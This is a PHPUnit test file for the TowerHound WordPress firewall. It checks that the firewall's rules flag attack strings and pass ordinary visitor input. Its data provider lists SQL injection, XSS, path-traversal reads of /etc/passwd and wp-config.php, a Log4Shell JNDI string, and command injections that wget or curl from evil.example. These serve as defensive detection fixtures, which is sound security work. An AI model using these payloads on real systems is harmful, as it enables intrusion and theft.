<?php
/**
 * Firewall rule tests.
 *
 * @package TowerHound
 */

use PHPUnit\Framework\TestCase;
use TowerHound\Firewall\Rules;

/**
 * Attack payloads must match; ordinary input must not.
 */
final class FirewallRulesTest extends TestCase {

	/**
	 * Attack payloads with the category they belong to.
	 *
	 * @return array
	 */
	public function attacks() {
		return array(
			array( "1' UNION SELECT user_pass FROM wp_users-- -", 'sqli' ),
			array( '1 UNION/**/ALL/**/SELECT 1,2,3', 'sqli' ),
			array( "1' or '1'='1", 'sqli' ),
			array( 'x" OR "a"="a', 'sqli' ),
			array( '1 or 1=1--', 'sqli' ),
			array( '1 AND SLEEP(5)', 'sqli' ),
			array( '1; DROP TABLE wp_users', 'sqli' ),
			array( "1 AND extractvalue(1,concat(0x7e,version()))", 'sqli' ),
			array( 'SELECT table_name FROM information_schema.tables', 'sqli' ),
			array( '<script>alert(1)</script>', 'xss' ),
			array( '%3Cscript%3Ealert(1)%3C/script%3E', 'xss' ),
			array( '%253Cscript%253E', 'xss' ),
			array( '<img src=x onerror=alert(1)>', 'xss' ),
			array( '<svg/onload=alert(1)>', 'xss' ),
			array( 'javascript:alert(document.domain)', 'xss' ),
			array( '<iframe src="https://evil.example">', 'xss' ),
			array( '../../../../etc/passwd', 'lfi' ),
			array( '..\\..\\windows\\win.ini', 'lfi' ),
			array( '../wp-config.php', 'lfi' ),
			array( 'php://filter/convert.base64-encode/resource=index.php', 'lfi' ),
			array( '/proc/self/environ', 'lfi' ),
			array( '<?php system("id"); ?>', 'rce' ),
			array( ';wget http://evil.example/x.sh', 'rce' ),
			array( '$(curl http://evil.example)', 'rce' ),
			array( 'O:8:"stdClass":0:{}', 'rce' ),
			array( '${jndi:ldap://evil.example/a}', 'rce' ),
		);
	}

	/**
	 * Input that ordinary visitors send.
	 *
	 * @return array
	 */
	public function benign() {
		return array(
			array( 'hello world' ),
			array( "don't stop me now" ),
			array( 'rock & roll; or 2 = 3' ),
			array( "it's 1=1 math" ),
			array( 'one or two = three' ),
			array( 'Great post! I would say it is 50/50 -- really. Email me: jane@example.com #thanks' ),
			array( 'The European Union selected a new committee.' ),
			array( 'Select your size from the dropdown; update your cart.' ),
			array( 'a/b/c.html' ),
			array( 'https://example.com/page?ref=newsletter&utm_source=mail' ),
			array( 'Price: $10 (incl. tax), 20% off' ),
			array( 'C:\\Users\\Public\\file.txt' ),
			array( 'I love JavaScript: it is great' ),
			array( 'Use <strong>bold</strong> and <em>italic</em> text' ),
			array( '{"title":"Hello","content":"World"}' ),
			array( 'Café menu — crème brûlée, naïve résumé' ),
			array( 'user@example.com' ),
			array( '12345' ),
			array( 'Click on "Save" to continue' ),
		);
	}

	/**
	 * @dataProvider attacks
	 *
	 * @param string $payload  Payload.
	 * @param string $category Expected category.
	 */
	public function test_attack_is_matched( $payload, $category ) {
		$hit = Rules::match( $payload, Rules::parameter_rules() );
		$this->assertNotNull( $hit, $payload );
		$this->assertSame( $category, $hit['category'], $payload );
	}

	/**
	 * @dataProvider benign
	 *
	 * @param string $value Ordinary input.
	 */
	public function test_benign_input_passes( $value ) {
		$this->assertNull( Rules::match( $value, Rules::parameter_rules() ), $value );
	}

	public function test_attack_tool_user_agent() {
		$this->assertNotNull( Rules::match( 'sqlmap/1.7.2#stable (https://sqlmap.org)', Rules::agent_rules() ) );
		$this->assertNull( Rules::match( 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36', Rules::agent_rules() ) );
	}

	public function test_sensitive_file_probe() {
		$this->assertNotNull( Rules::match( '/.env', Rules::path_rules() ) );
		$this->assertNotNull( Rules::match( '/wp-config.php.bak', Rules::path_rules() ) );
		$this->assertNotNull( Rules::match( '/.git/config', Rules::path_rules() ) );
		$this->assertNull( Rules::match( '/blog/2026/12/hello-world/', Rules::path_rules() ) );
		$this->assertNull( Rules::match( '/wp-json/wp/v2/posts', Rules::path_rules() ) );
	}
}
